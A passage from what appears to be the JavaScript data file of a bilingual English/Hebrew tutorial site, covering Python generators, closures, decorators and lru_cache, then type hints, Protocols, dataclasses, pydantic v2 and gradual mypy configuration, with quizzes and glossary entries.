    { cmd: `python -c "m=map(str.upper,'ab'); print(list(m), list(m))"`, what: { en: "Iterators are one-pass: the second list() is empty.", he: "iterators הם חד-פעמיים: ה-list() השני ריק." } },
    { cmd: `python -c "import functools
@functools.lru_cache(maxsize=2)
def sq(x): return x*x
[sq(i) for i in (1,2,1,3,1)]; print(sq.cache_info())"`, what: { en: "See lru_cache hits, misses and evictions with maxsize=2.", he: "תראה hits, misses ופינויים של lru_cache עם maxsize=2." } },
    { cmd: `/usr/bin/time -v python -c "print(sum(1 for _ in open('/var/log/syslog', errors='replace')))" 2>&1 | grep -E "Maximum resident|^[0-9]"`, what: { en: "Count lines of a big file lazily and check that max RSS stays tiny (Linux).", he: "ספור שורות של קובץ גדול בעצלות ובדוק שה-RSS המקסימלי נשאר קטן (Linux)." } }
  ],
  mnemonic: {
    en: "Iter-Next-Stop. Yield is a pause button. Closures remember the variable, not the value. Wrap with wraps. With means finally.",
    he: "Iter-Next-Stop. yield הוא כפתור pause. closure זוכר את המשתנה, לא את הערך. עוטפים עם wraps. with פירושו finally."
  },
  pitfalls: [
    { en: "Iterating a generator, file or map() result twice. The second pass yields nothing and raises no error.", he: "לעבור פעמיים על generator, קובץ או תוצאה של map(). המעבר השני לא מחזיר כלום ולא זורק שגיאה." },
    { en: "Lambdas or threads created in a loop that reference the loop variable: they all see its final value. Bind it with a default argument, functools.partial, or pass it as an explicit argument.", he: "lambdas או threads שנוצרים בלולאה ומשתמשים במשתנה הלולאה: כולם רואים את הערך האחרון שלו. קשור אותו עם ארגומנט ברירת מחדל, עם functools.partial, או העבר אותו כארגומנט מפורש." },
    { en: "Writing a decorator without functools.wraps: every function is now called 'wrapper' in logs and metrics, and frameworks that inspect signatures (FastAPI, Typer, pytest fixtures) break.", he: "decorator בלי functools.wraps: עכשיו כל פונקציה נקראת 'wrapper' בלוגים וב-metrics, ו-frameworks שבודקים חתימות (FastAPI, Typer, fixtures של pytest) נשברים." },
    { en: "Using @cache or @lru_cache on methods or on functions with unbounded keys: instances are never freed and memory grows until the OOM killer arrives.", he: "@cache או @lru_cache על מתודות או על פונקציות עם אינסוף מפתחות: מופעים לא משתחררים לעולם והזיכרון גדל עד שה-OOM killer מגיע." }
  ],
  interview: [
    {
      q: { en: "How would you find the top 10 error paths in 50 GB of gzipped JSON logs on a box with 2 GB of RAM, in pure Python?", he: "איך תמצא את 10 ה-paths עם הכי הרבה שגיאות ב-50 GB של לוגי JSON דחוסים ב-gzip, על מכונה עם 2 GB של RAM, ב-Python טהור?" },
      a: { en: "Stream it with a generator pipeline: iterate files sorted by name, open each with gzip.open in text mode and yield lines (yield from f), parse with json.loads inside a generator that skips and counts malformed lines, filter status >= 500 with a generator expression, and feed paths into a collections.Counter. Memory is one line plus the Counter (bounded by distinct paths; normalize ids out of paths so cardinality stays low). To use more cores, process files in parallel with ProcessPoolExecutor, each returning its own Counter, then sum the Counters. Never call readlines() or build intermediate lists.", he: "streaming עם pipeline של generators: עוברים על הקבצים ממוינים לפי שם, פותחים כל אחד עם gzip.open במצב טקסט ומחזירים שורות (yield from f), מפענחים עם json.loads בתוך generator שמדלג על שורות פגומות וסופר אותן, מסננים status >= 500 עם generator expression, ומזינים את ה-paths ל-collections.Counter. הזיכרון הוא שורה אחת ועוד ה-Counter (שחסום במספר ה-paths השונים; מנרמלים ids מתוך ה-paths כדי שה-cardinality תישאר נמוכה). כדי לנצל עוד ליבות, מעבדים קבצים במקביל עם ProcessPoolExecutor, כל אחד מחזיר Counter משלו, ואז מחברים את ה-Counters. אף פעם לא readlines() ולא lists באמצע." }
    },
    {
      q: { en: "Write a decorator that retries a function with exponential backoff. What would you be careful about?", he: "כתוב decorator שעושה retry לפונקציה עם exponential backoff. ממה תיזהר?" },
      a: { en: "A three-layer parameterized decorator: retry(attempts, base, cap, on=exceptions) returns deco(fn), which returns a functools.wraps'd wrapper looping over attempts, catching only the listed transient exceptions, sleeping random.uniform(0, min(cap, base * 2**i)) (full jitter) and re-raising after the last attempt. Care points: only retry idempotent operations (or use idempotency keys); never catch broad Exception (you would retry bugs and KeyboardInterrupt-like cases); cap total time so you stay inside the caller's deadline; log each retry with the attempt number; avoid retry storms when every layer retries (3 layers x 3 retries = 27 calls); write an async version with asyncio.sleep for coroutines; respect Retry-After on 429/503.", he: "decorator עם פרמטרים בשלוש שכבות: retry(attempts, base, cap, on=exceptions) מחזיר deco(fn), שמחזיר wrapper עטוף ב-functools.wraps שרץ בלולאה על הניסיונות, תופס רק את ה-exceptions הזמניים שהוגדרו, ישן random.uniform(0, min(cap, base * 2**i)) (full jitter) וזורק מחדש אחרי הניסיון האחרון. נקודות זהירות: retry רק לפעולות idempotent (או עם idempotency keys); אף פעם לא לתפוס Exception כללי (תעשה retry לבאגים); תקרה לזמן הכולל כדי להישאר בתוך ה-deadline של הקורא; לוג לכל retry עם מספר הניסיון; להימנע מסערת retries כשכל שכבה עושה retry (3 שכבות כפול 3 retries זה 27 קריאות); גרסת async עם asyncio.sleep ל-coroutines; לכבד Retry-After ב-429/503." }
    }
  ],
  quiz: [
    {
      q: { en: "What does <code>[lambda: i for i in range(3)]</code> return when you call each lambda?", he: "מה מחזירה כל lambda ב-[lambda: i for i in range(3)] כשקוראים לה?" },
      options: [ { en: "0, 1, 2", he: "0, 1, 2" }, { en: "2, 2, 2", he: "2, 2, 2" }, { en: "NameError", he: "NameError" }, { en: "0, 0, 0", he: "0, 0, 0" } ],
      answer: 1,
      explain: { en: "Closures capture the variable i, looked up when called; by then the loop finished with i == 2.", he: "closures תופסים את המשתנה i, שנבדק רק בזמן הקריאה; אז הלולאה כבר הסתיימה עם i == 2." }
    },
    {
      q: { en: "Why does a generator pipeline process a 50 GB file in constant memory?", he: "למה pipeline של generators מעבד קובץ של 50 GB בזיכרון קבוע?" },
      options: [ { en: "Generators compress data in RAM", he: "generators דוחסים מידע ב-RAM" }, { en: "Each next() pulls one item through every stage; nothing is materialized", he: "כל next() מושך פריט אחד דרך כל השלבים; שום דבר לא נשמר כולו בזיכרון" }, { en: "Python memory-maps the file automatically", he: "Python עושה memory-map לקובץ אוטומטית" }, { en: "The GIL limits memory usage", he: "ה-GIL מגביל את השימוש בזיכרון" } ],
      answer: 1,
      explain: { en: "Generators are lazy: only the current item (and each stage's suspended frame) exists at any moment.", he: "generators עצלים: בכל רגע קיים רק הפריט הנוכחי (וה-frame המושהה של כל שלב)." }
    },
    {
      q: { en: "What does functools.wraps do in a decorator?", he: "מה functools.wraps עושה בתוך decorator?" },
      options: [ { en: "Makes the function thread-safe", he: "הופך את הפונקציה ל-thread-safe" }, { en: "Copies __name__, __doc__, etc. to the wrapper and sets __wrapped__", he: "מעתיק __name__, __doc__ וכו' ל-wrapper וקובע __wrapped__" }, { en: "Caches the function's results", he: "שומר את התוצאות של הפונקציה ב-cache" }, { en: "Converts it to a coroutine", he: "הופך אותה ל-coroutine" } ],
      answer: 1,
      explain: { en: "Without it the wrapper hides the original identity from logs, metrics, docs and signature-inspecting frameworks.", he: "בלעדיו ה-wrapper מסתיר את הזהות המקורית מלוגים, metrics, תיעוד ו-frameworks שבודקים חתימות." }
    },
    {
      q: { en: "In a @contextmanager generator, where must cleanup code go so it runs when the with-block raises?", he: "ב-generator עם @contextmanager, איפה חייב להיות קוד הניקוי כדי שירוץ כשבלוק ה-with זורק?" },
      options: [ { en: "Before the yield", he: "לפני ה-yield" }, { en: "In a finally (or except) around the yield", he: "ב-finally (או except) סביב ה-yield" }, { en: "Anywhere after the yield", he: "בכל מקום אחרי ה-yield" }, { en: "In __del__", he: "ב-__del__" } ],
      answer: 1,
      explain: { en: "The exception is thrown into the generator at the yield point; plain code after yield never runs.", he: "ה-exception נזרק לתוך ה-generator בנקודת ה-yield; קוד רגיל אחרי ה-yield לא רץ בכלל." }
    }
  ],
  related: ["py-data-model", "py-asyncio-deep", "py-performance-memory", "py-stdlib-for-infra", "pr-design-patterns", "python-infra-toolbox"]
});

INFRA.glossary.push({ term: "Generator", track: "python", def: { en: "A function with yield that returns a lazy iterator; each next() resumes it until the next yield, so values are produced on demand in constant memory.", he: "פונקציה עם yield שמחזירה iterator עצל; כל next() ממשיך אותה עד ה-yield הבא, כך שערכים נוצרים לפי דרישה בזיכרון קבוע." }, lesson: "py-iterators-generators-decorators", aliases: ["generators", "yield", "generator expression"] });
INFRA.glossary.push({ term: "Iterator protocol", track: "python", def: { en: "The __iter__/__next__ contract behind every for loop: next() returns items until it raises StopIteration.", he: "החוזה של __iter__/__next__ שמאחורי כל לולאת for: next() מחזיר פריטים עד שהוא זורק StopIteration." }, lesson: "py-iterators-generators-decorators", aliases: ["iterator", "iterable"] });
INFRA.glossary.push({ term: "Closure", track: "python", def: { en: "A nested function that keeps references to variables of its enclosing scope; it captures the variable, not the value, which causes late-binding bugs in loops.", he: "פונקציה מקוננת ששומרת references למשתנים של ה-scope העוטף; היא תופסת את המשתנה ולא את הערך, וזה גורם לבאגים של late binding בלולאות." }, lesson: "py-iterators-generators-decorators", aliases: ["closures", "late binding"] });
INFRA.glossary.push({ term: "Context manager", track: "python", def: { en: "An object used with 'with' whose __enter__/__exit__ guarantee setup and cleanup (files, locks, transactions), even when the block raises.", he: "אובייקט שמשמש עם with, שה-__enter__ וה-__exit__ שלו מבטיחים הכנה וניקוי (קבצים, locks, טרנזקציות), גם כשהבלוק זורק." }, lesson: "py-iterators-generators-decorators", aliases: ["context managers", "contextmanager"] });

INFRA.lessons.push({
  id: "py-typing-validation",
  track: "python",
  order: 3,
  icon: "🏷️",
  level: 2,
  minutes: 17,
  title: { en: "Type Hints, Protocols, Dataclasses and Pydantic: Typing and Validation in Practice", he: "Type hints, Protocols, dataclasses ו-Pydantic: טיפוסים ו-validation בפועל" },
  tldr: {
    en: "Type hints are checked by tools (mypy, pyright) before runtime and ignored by the interpreter at runtime. Use them everywhere inside your code; at the boundaries where untrusted data enters (HTTP, env, files, queues) parse it once with pydantic into typed objects. Dataclasses for internal records, pydantic for external input, Protocol for 'anything with these methods'.",
    he: "Type hints נבדקים על ידי כלים (mypy, pyright) לפני הריצה, וה-interpreter מתעלם מהם בזמן ריצה. משתמשים בהם בכל מקום בתוך הקוד; בגבולות שבהם נכנס מידע לא אמין (HTTP, משתני סביבה, קבצים, תורים) מפענחים אותו פעם אחת עם pydantic לאובייקטים עם טיפוסים. dataclasses לרשומות פנימיות, pydantic לקלט חיצוני, ו-Protocol ל'כל דבר שיש לו את המתודות האלה'."
  },
  analogy: {
    en: "Type hints are the labels on cables in a server room: the electricians (mypy, pyright, your IDE) read them during the planning review and shout when someone plans to plug a 48V cable into a 12V port. But the labels do not stop anyone from physically plugging it in at 3 a.m. Pydantic is the fuse box at the building's entrance: every cable coming from outside gets measured once, and anything out of spec is rejected before it reaches the racks.",
    he: "Type hints הם התוויות על הכבלים בחדר השרתים: החשמלאים (mypy, pyright, ה-IDE שלך) קוראים אותן בסקירת התכנון וצועקים כשמישהו מתכנן לחבר כבל של 48V לשקע של 12V. אבל התוויות לא מונעות מאף אחד לחבר אותו פיזית ב-3 בלילה. Pydantic הוא לוח החשמל בכניסה לבניין: כל כבל שמגיע מבחוץ נמדד פעם אחת, וכל מה שלא עומד במפרט נדחה לפני שהוא מגיע לארונות."
  },
  sections: [
    {
      h: { en: "What type hints do, and what they do NOT do", he: "מה type hints עושים, ומה הם לא עושים" },
      body: {
        en: `<p>Annotations are stored as metadata (<code>f.__annotations__</code>) and otherwise <strong>ignored at runtime</strong>. This runs happily:</p>
<pre>def scale(replicas: int) -&gt; int:
    return replicas * 2

scale("3")        # returns '33': no error at runtime
                  # mypy: error: Argument 1 to "scale" has incompatible type "str"; expected "int"  [arg-type]</pre>
<p>The value comes from a <strong>static checker</strong> in the editor and in CI, which finds whole classes of bugs before deploy: <code>None</code> where a value is required (the number one finding when typing a legacy codebase), wrong argument order, misspelled attributes, forgotten <code>await</code>, missing cases in a <code>match</code>.</p>
<table>
<tr><th></th><th>mypy</th><th>pyright</th></tr>
<tr><td>Written in</td><td>Python (compiled with mypyc)</td><td>TypeScript (Node); powers Pylance in VS Code</td></tr>
<tr><td>Speed</td><td>Slower on big repos; incremental cache helps</td><td>Fast; good for editor feedback</td></tr>
<tr><td>Default on unannotated functions</td><td>Skips their bodies unless <code>--check-untyped-defs</code></td><td>Infers and checks them</td></tr>
<tr><td>Plugins</td><td>Yes (Django, pydantic, SQLAlchemy)</td><td>No plugins; relies on standard typing features</td></tr>
</table>
<p>Newer Rust-based checkers (Astral's <code>ty</code>, Meta's <code>pyrefly</code>) appeared in 2025 and are much faster; check their maturity before making them the CI gate. Modern syntax to know: <code>list[int]</code> and <code>dict[str, int]</code> (3.9+), <code>X | None</code> instead of <code>Optional[X]</code> (3.10+), <code>Self</code> (3.11+), PEP 695 generics <code>def first[T](xs: list[T]) -&gt; T</code> and <code>type Json = dict[str, "Json"] | list["Json"] | str | int | float | bool | None</code> (3.12+). In 3.14, annotations are evaluated lazily (PEP 649/749), so forward references no longer need quotes.</p>
<blockquote>⚠️ Production tip: <code>Optional[int]</code> means "int or None", not "optional argument". A parameter is optional only if it has a default.</blockquote>`,
        he: `<p>Annotations נשמרות כ-metadata (<code>f.__annotations__</code>), ומעבר לזה <strong>מתעלמים מהן בזמן ריצה</strong>. הקוד הזה רץ בלי בעיה:</p>
<pre>def scale(replicas: int) -&gt; int:
    return replicas * 2

scale("3")        # returns '33': no error at runtime
                  # mypy: error: Argument 1 to "scale" has incompatible type "str"; expected "int"  [arg-type]</pre>
<p>הערך מגיע מ-<strong>static checker</strong> בעורך וב-CI, שמוצא משפחות שלמות של באגים לפני ה-deploy: <code>None</code> במקום שבו חייב להיות ערך (הממצא מספר אחת כשמוסיפים טיפוסים לקוד legacy), סדר ארגומנטים שגוי, שמות שדות עם שגיאת כתיב, <code>await</code> שנשכח, ומקרים חסרים ב-<code>match</code>.</p>
<table>
<tr><th></th><th>mypy</th><th>pyright</th></tr>
<tr><td>כתוב ב-</td><td>Python (מקומפל עם mypyc)</td><td>TypeScript (Node); מניע את Pylance ב-VS Code</td></tr>
<tr><td>מהירות</td><td>איטי יותר בריפו גדול; ה-cache האינקרמנטלי עוזר</td><td>מהיר; טוב לפידבק בעורך</td></tr>
<tr><td>פונקציות בלי annotations</td><td>מדלג על הגוף שלהן, אלא אם יש <code>--check-untyped-defs</code></td><td>מסיק טיפוסים ובודק אותן</td></tr>
<tr><td>Plugins</td><td>כן (Django, pydantic, SQLAlchemy)</td><td>אין plugins; נשען על יכולות typing סטנדרטיות</td></tr>
</table>
<p>ב-2025 הופיעו checkers חדשים שכתובים ב-Rust (<code>ty</code> של Astral ו-<code>pyrefly</code> של Meta) והם הרבה יותר מהירים; בדוק את הבשלות שלהם לפני שאתה הופך אותם לשער ב-CI. תחביר מודרני שכדאי להכיר: <code>list[int]</code> ו-<code>dict[str, int]</code> (מגרסה 3.9), <code>X | None</code> במקום <code>Optional[X]</code> (מגרסה 3.10), <code>Self</code> (מגרסה 3.11), ה-generics של PEP 695 <code>def first[T](xs: list[T]) -&gt; T</code> ו-<code>type Json = dict[str, "Json"] | list["Json"] | str | int | float | bool | None</code> (מגרסה 3.12). ב-3.14 ה-annotations מחושבות בעצלות (PEP 649/749), כך ש-forward references כבר לא צריכים מרכאות.</p>
<blockquote>⚠️ טיפ לפרודקשן: <code>Optional[int]</code> פירושו "int או None", לא "ארגומנט אופציונלי". פרמטר הוא אופציונלי רק אם יש לו ערך ברירת מחדל.</blockquote>`
      }
    },
    {
      h: { en: "Protocol vs ABC, TypedDict, Literal and exhaustiveness", he: "Protocol מול ABC, TypedDict, Literal ובדיקת שלמות" },
      body: {
        en: `<p><strong>ABC</strong> (nominal typing): a class must <em>inherit</em> from the base to count. <strong>Protocol</strong> (structural typing, PEP 544): anything with matching methods counts, no inheritance needed. Static duck typing; ideal for dependencies you don't own and for test fakes.</p>
<pre>from typing import Protocol, Literal, TypedDict, NotRequired, assert_never

class BlobStore(Protocol):
    def put(self, key: str, data: bytes) -&gt; None: ...
    def get(self, key: str) -&gt; bytes: ...

class S3Store:                       # no inheritance from BlobStore
    def put(self, key: str, data: bytes) -&gt; None: ...
    def get(self, key: str) -&gt; bytes: ...

class FakeStore:                     # for tests: a dict, still a BlobStore
    def __init__(self) -&gt; None: self.d: dict[str, bytes] = {}
    def put(self, key: str, data: bytes) -&gt; None: self.d[key] = data
    def get(self, key: str) -&gt; bytes: return self.d[key]

def backup(store: BlobStore, path: str) -&gt; None: ...
backup(S3Store(), "/data")            # OK
backup(FakeStore(), "/data")          # OK

Env = Literal["dev", "staging", "prod"]

class DeployEvent(TypedDict):          # typed shape for an existing dict/JSON
    service: str
    env: Env
    replicas: int
    canary: NotRequired[bool]

def approvals_needed(env: Env) -&gt; int:
    match env:
        case "dev": return 0
        case "staging": return 1
        case "prod": return 2
        case _: assert_never(env)      # add "dr" to Env and the checker flags this line</pre>
<ul>
<li>Use <strong>ABC</strong> when you want shared implementation or a hard runtime check (<code>TypeError: Can't instantiate abstract class</code>).</li>
<li><code>@runtime_checkable</code> lets <code>isinstance(x, BlobStore)</code> work, but it only checks that the method names exist, not their signatures.</li>
<li><strong>TypedDict</strong> is just a <code>dict</code> at runtime: zero cost, zero validation. Good for typing JSON you already trust.</li>
</ul>`,
        he: `<p><strong>ABC</strong> (nominal typing): מחלקה נחשבת רק אם היא <em>יורשת</em> מהבסיס. <strong>Protocol</strong> (structural typing, PEP 544): כל מה שיש לו מתודות תואמות נחשב, בלי ירושה. זה duck typing סטטי; אידיאלי לתלויות שלא שייכות לך ול-fakes בבדיקות.</p>
<pre>from typing import Protocol, Literal, TypedDict, NotRequired, assert_never

class BlobStore(Protocol):
    def put(self, key: str, data: bytes) -&gt; None: ...
    def get(self, key: str) -&gt; bytes: ...

class S3Store:                       # no inheritance from BlobStore
    def put(self, key: str, data: bytes) -&gt; None: ...
    def get(self, key: str) -&gt; bytes: ...

class FakeStore:                     # for tests: a dict, still a BlobStore
    def __init__(self) -&gt; None: self.d: dict[str, bytes] = {}
    def put(self, key: str, data: bytes) -&gt; None: self.d[key] = data
    def get(self, key: str) -&gt; bytes: return self.d[key]

def backup(store: BlobStore, path: str) -&gt; None: ...
backup(S3Store(), "/data")            # OK
backup(FakeStore(), "/data")          # OK

Env = Literal["dev", "staging", "prod"]

class DeployEvent(TypedDict):          # typed shape for an existing dict/JSON
    service: str
    env: Env
    replicas: int
    canary: NotRequired[bool]

def approvals_needed(env: Env) -&gt; int:
    match env:
        case "dev": return 0
        case "staging": return 1
        case "prod": return 2
        case _: assert_never(env)      # add "dr" to Env and the checker flags this line</pre>
<ul>
<li>משתמשים ב-<strong>ABC</strong> כשרוצים מימוש משותף או בדיקה קשיחה בזמן ריצה (<code>TypeError: Can't instantiate abstract class</code>).</li>
<li><code>@runtime_checkable</code> מאפשר ל-<code>isinstance(x, BlobStore)</code> לעבוד, אבל הוא בודק רק שהשמות של המתודות קיימים, לא את החתימות.</li>
<li><strong>TypedDict</strong> הוא סתם <code>dict</code> בזמן ריצה: אפס עלות, אפס validation. טוב לתת טיפוסים ל-JSON שאתה כבר סומך עליו.</li>
</ul>`
      }
    },
    {
      h: { en: "dataclasses vs attrs vs pydantic v2", he: "dataclasses מול attrs מול pydantic v2" },
      body: {
        en: `<pre>from dataclasses import dataclass, field

@dataclass(frozen=True, slots=True, kw_only=True)    # slots/kw_only: 3.10+
class Target:
    host: str
    port: int = 443
    tags: tuple[str, ...] = ()                        # immutable default
    labels: dict[str, str] = field(default_factory=dict)

t = Target(host="api.internal", port="8443")          # no error! dataclasses don't validate
t.port = 1                                            # FrozenInstanceError</pre>
<table>
<tr><th></th><th>dataclasses (stdlib)</th><th>attrs</th><th>pydantic v2</th></tr>
<tr><td>Purpose</td><td>Boilerplate-free records</td><td>Same, more features, older and faster-moving</td><td>Parse and validate untrusted data</td></tr>
<tr><td>Runtime validation</td><td>None</td><td>Opt-in validators</td><td>Always; coerces <code>"8443"</code> to <code>8443</code> in lax mode</td></tr>
<tr><td>Speed to construct</td><td>Fast</td><td>Fast</td><td>Slower per object (core in Rust, still does real work)</td></tr>
<tr><td>JSON in/out, JSON Schema</td><td>No</td><td>Via cattrs</td><td>Built in: <code>model_validate_json</code>, <code>model_dump_json</code>, <code>model_json_schema</code></td></tr>
<tr><td>Use for</td><td>Internal domain objects, value objects</td><td>Same, when you need converters/validators without pydantic</td><td>API bodies, config, messages from queues, LLM tool output</td></tr>
</table>
<pre>from pydantic import BaseModel, ConfigDict, Field, field_validator

class ScaleRequest(BaseModel):
    model_config = ConfigDict(extra="forbid", frozen=True)   # unknown fields = error
    service: str = Field(pattern=r"^[a-z][a-z0-9-]{1,40}$")
    replicas: int = Field(ge=0, le=200)
    env: Literal["dev", "staging", "prod"]

    @field_validator("service")
    @classmethod
    def not_reserved(cls, v: str) -&gt; str:
        if v in {"kube-system", "default"}:
            raise ValueError("reserved name")
        return v

req = ScaleRequest.model_validate_json(raw_body)   # bytes in, typed object out
# pydantic_core._pydantic_core.ValidationError: 1 validation error for ScaleRequest
# replicas
#   Input should be less than or equal to 200 [type=less_than_equal, input_value=5000, input_type=int]</pre>
<p>v1 to v2 renames to remember: <code>parse_obj</code> → <code>model_validate</code>, <code>.dict()</code> → <code>model_dump()</code>, <code>@validator</code> → <code>@field_validator</code>, <code>class Config</code> → <code>model_config</code>, <code>BaseSettings</code> moved to the separate <code>pydantic-settings</code> package. Use <code>TypeAdapter(list[Target])</code> to validate types that are not models. Config from environment variables with <code>pydantic-settings</code> is covered in <a href="#/lesson/python-infra-toolbox">the Python infra toolbox lesson</a>.</p>`,
        he: `<pre>from dataclasses import dataclass, field

@dataclass(frozen=True, slots=True, kw_only=True)    # slots/kw_only: 3.10+
class Target:
    host: str
    port: int = 443
    tags: tuple[str, ...] = ()                        # immutable default
    labels: dict[str, str] = field(default_factory=dict)

t = Target(host="api.internal", port="8443")          # no error! dataclasses don't validate
t.port = 1                                            # FrozenInstanceError</pre>
<table>
<tr><th></th><th>dataclasses (stdlib)</th><th>attrs</th><th>pydantic v2</th></tr>
<tr><td>מטרה</td><td>רשומות בלי boilerplate</td><td>אותו דבר, עם יותר יכולות, ותיק יותר ומתפתח מהר יותר</td><td>פענוח ו-validation של מידע לא אמין</td></tr>
<tr><td>Validation בזמן ריצה</td><td>אין</td><td>validators לפי בחירה</td><td>תמיד; במצב lax ממיר <code>"8443"</code> ל-<code>8443</code></td></tr>
<tr><td>מהירות יצירה</td><td>מהיר</td><td>מהיר</td><td>איטי יותר לכל אובייקט (הליבה ב-Rust, אבל היא עושה עבודה אמיתית)</td></tr>
<tr><td>JSON פנימה והחוצה, JSON Schema</td><td>לא</td><td>דרך cattrs</td><td>מובנה: <code>model_validate_json</code>, <code>model_dump_json</code>, <code>model_json_schema</code></td></tr>
<tr><td>מתי</td><td>אובייקטי domain פנימיים, value objects</td><td>אותו דבר, כשצריך converters ו-validators בלי pydantic</td><td>גופי API, config, הודעות מתורים, פלט של tools ב-LLM</td></tr>
</table>
<pre>from pydantic import BaseModel, ConfigDict, Field, field_validator

class ScaleRequest(BaseModel):
    model_config = ConfigDict(extra="forbid", frozen=True)   # unknown fields = error
    service: str = Field(pattern=r"^[a-z][a-z0-9-]{1,40}$")
    replicas: int = Field(ge=0, le=200)
    env: Literal["dev", "staging", "prod"]

    @field_validator("service")
    @classmethod
    def not_reserved(cls, v: str) -&gt; str:
        if v in {"kube-system", "default"}:
            raise ValueError("reserved name")
        return v

req = ScaleRequest.model_validate_json(raw_body)   # bytes in, typed object out
# pydantic_core._pydantic_core.ValidationError: 1 validation error for ScaleRequest
# replicas
#   Input should be less than or equal to 200 [type=less_than_equal, input_value=5000, input_type=int]</pre>
<p>שינויי שמות מ-v1 ל-v2 שכדאי לזכור: <code>parse_obj</code> הפך ל-<code>model_validate</code>, <code>.dict()</code> ל-<code>model_dump()</code>, <code>@validator</code> ל-<code>@field_validator</code>, <code>class Config</code> ל-<code>model_config</code>, ו-<code>BaseSettings</code> עבר לחבילה נפרדת, <code>pydantic-settings</code>. ל-validation של טיפוסים שאינם models משתמשים ב-<code>TypeAdapter(list[Target])</code>. קריאת config ממשתני סביבה עם <code>pydantic-settings</code> מכוסה ב<a href="#/lesson/python-infra-toolbox">שיעור על ארגז הכלים של Python לתשתיות</a>.</p>`
      }
    },
    {
      h: { en: "Parse, don't validate: types at the boundary", he: "Parse, don't validate: טיפוסים בגבול" },
      body: {
        en: `<p>The idea from <a href="#/lesson/pr-input-validation">the input validation lesson</a>, in Python: convert raw input into a type that <em>cannot represent invalid states</em>, once, at the edge. Inside, functions accept <code>ScaleRequest</code>, not <code>dict</code>, so they never re-check and the type checker proves nobody passes raw data in.</p>
<pre>  HTTP body / env / YAML / SQS message   (untrusted: dict[str, Any], str, bytes)
           │
           ▼   ScaleRequest.model_validate_json(...)   &lt;- the ONE place errors become 400s
  ScaleRequest (frozen, typed)
           │
           ▼   plan = build_plan(req)      # pure, typed, no isinstance checks
  Plan (dataclass) ──▶ apply(plan, k8s: K8sClient)   # K8sClient is a Protocol, faked in tests</pre>
<ul>
<li>Don't use pydantic models as your internal domain objects everywhere: validation on every construction costs CPU and couples the core to the wire format. Convert to dataclasses after the edge if the hot path builds millions of objects.</li>
<li>Use <code>NewType</code> to make ids distinct at zero runtime cost: <code>UserId = NewType("UserId", int)</code> stops passing an <code>OrderId</code> where a <code>UserId</code> is expected.</li>
<li>Strict mode (<code>ConfigDict(strict=True)</code>) refuses coercion (<code>"5"</code> stays an error). Use it for internal service-to-service contracts; lax mode is friendlier for config files and query strings.</li>
<li>Datetimes: require tz-aware values (<code>AwareDatetime</code>) at the boundary; see <a href="#/lesson/pr-time-timestamps">time and timestamps</a>.</li>
</ul>`,
        he: `<p>הרעיון מ<a href="#/lesson/pr-input-validation">השיעור על input validation</a>, ב-Python: ממירים קלט גולמי לטיפוס <em>שלא יכול לייצג מצב לא חוקי</em>, פעם אחת, בקצה. בפנים, פונקציות מקבלות <code>ScaleRequest</code> ולא <code>dict</code>, כך שהן אף פעם לא בודקות שוב, וה-type checker מוכיח שאף אחד לא מעביר פנימה מידע גולמי.</p>
<pre>  HTTP body / env / YAML / SQS message   (untrusted: dict[str, Any], str, bytes)
           │
           ▼   ScaleRequest.model_validate_json(...)   &lt;- the ONE place errors become 400s
  ScaleRequest (frozen, typed)
           │
           ▼   plan = build_plan(req)      # pure, typed, no isinstance checks
  Plan (dataclass) ──▶ apply(plan, k8s: K8sClient)   # K8sClient is a Protocol, faked in tests</pre>
<ul>
<li>אל תשתמש ב-models של pydantic כאובייקטי ה-domain הפנימיים בכל מקום: validation בכל יצירה עולה CPU וקושר את הליבה לפורמט של התקשורת. אם ה-hot path בונה מיליוני אובייקטים, המר ל-dataclasses אחרי הקצה.</li>
<li>השתמש ב-<code>NewType</code> כדי להפריד בין סוגי ids בלי עלות בזמן ריצה: <code>UserId = NewType("UserId", int)</code> מונע העברה של <code>OrderId</code> במקום שמצפה ל-<code>UserId</code>.</li>
<li>מצב strict (<code>ConfigDict(strict=True)</code>) מסרב להמרות (<code>"5"</code> נשאר שגיאה). מתאים לחוזים פנימיים בין שירותים; מצב lax ידידותי יותר לקבצי config ול-query strings.</li>
<li>תאריכים: דרוש ערכים עם timezone (<code>AwareDatetime</code>) בגבול; ראה <a href="#/lesson/pr-time-timestamps">זמן ו-timestamps</a>.</li>
</ul>`
      }
    },
    {
      h: { en: "Gradual typing a legacy codebase in CI", he: "הוספת טיפוסים הדרגתית לקוד legacy ב-CI" },
      body: {
        en: `<p>You can't flip <code>--strict</code> on 300k lines. Ratchet instead: every new or touched module is strict, the rest is tolerated, and the bar only moves up.</p>
<pre># pyproject.toml
[tool.mypy]
python_version = "3.12"
warn_unused_ignores = true          # stale ignores become errors
warn_redundant_casts = true
check_untyped_defs = true
disallow_untyped_defs = false       # global: lenient

[[tool.mypy.overrides]]
module = ["billing.*", "deploy.planner"]
strict = true                       # new code: strict

[[tool.mypy.overrides]]
module = ["legacy.reports.*"]
ignore_errors = true                # quarantined, shrinks over time

[[tool.mypy.overrides]]
module = ["some_untyped_vendor_lib.*"]
ignore_missing_imports = true</pre>
<ol>
<li>Start with <code>check_untyped_defs</code> and fix real bugs (mostly <code>None</code> handling).</li>
<li>Add stubs: <code>types-requests</code>, <code>types-PyYAML</code>, <code>boto3-stubs[s3,ec2]</code>.</li>
<li>Type the boundaries first (public functions of each package, API handlers); inference fills a lot of the inside.</li>
<li>Always write specific ignores: <code># type: ignore[union-attr]</code>, never a bare <code># type: ignore</code>.</li>
<li>Run the checker in CI on every PR (<code>uv run mypy .</code> or <code>pyright</code>), plus <code>ruff</code> for lint. Track the count of ignores and <code>Any</code> as a metric (<code>mypy --html-report</code> or <code>--any-exprs-report</code>).</li>
</ol>
<blockquote>💡 Real world: a team typing a 120k-line deploy tool found 31 real bugs in the first two weeks, 22 of them <code>Optional</code> values used without a check, three of which matched past incidents ("AttributeError: 'NoneType' object has no attribute 'spec'" when a Deployment was missing).</blockquote>`,
        he: `<p>אי אפשר להדליק <code>--strict</code> על 300k שורות. במקום זה עושים ratchet: כל מודול חדש או שנגעו בו הוא strict, את השאר סובלים, והרף רק עולה.</p>
<pre># pyproject.toml
[tool.mypy]
python_version = "3.12"
warn_unused_ignores = true          # stale ignores become errors
warn_redundant_casts = true
check_untyped_defs = true
disallow_untyped_defs = false       # global: lenient

[[tool.mypy.overrides]]
module = ["billing.*", "deploy.planner"]
strict = true                       # new code: strict

[[tool.mypy.overrides]]
module = ["legacy.reports.*"]
ignore_errors = true                # quarantined, shrinks over time

[[tool.mypy.overrides]]
module = ["some_untyped_vendor_lib.*"]
ignore_missing_imports = true</pre>
<ol>
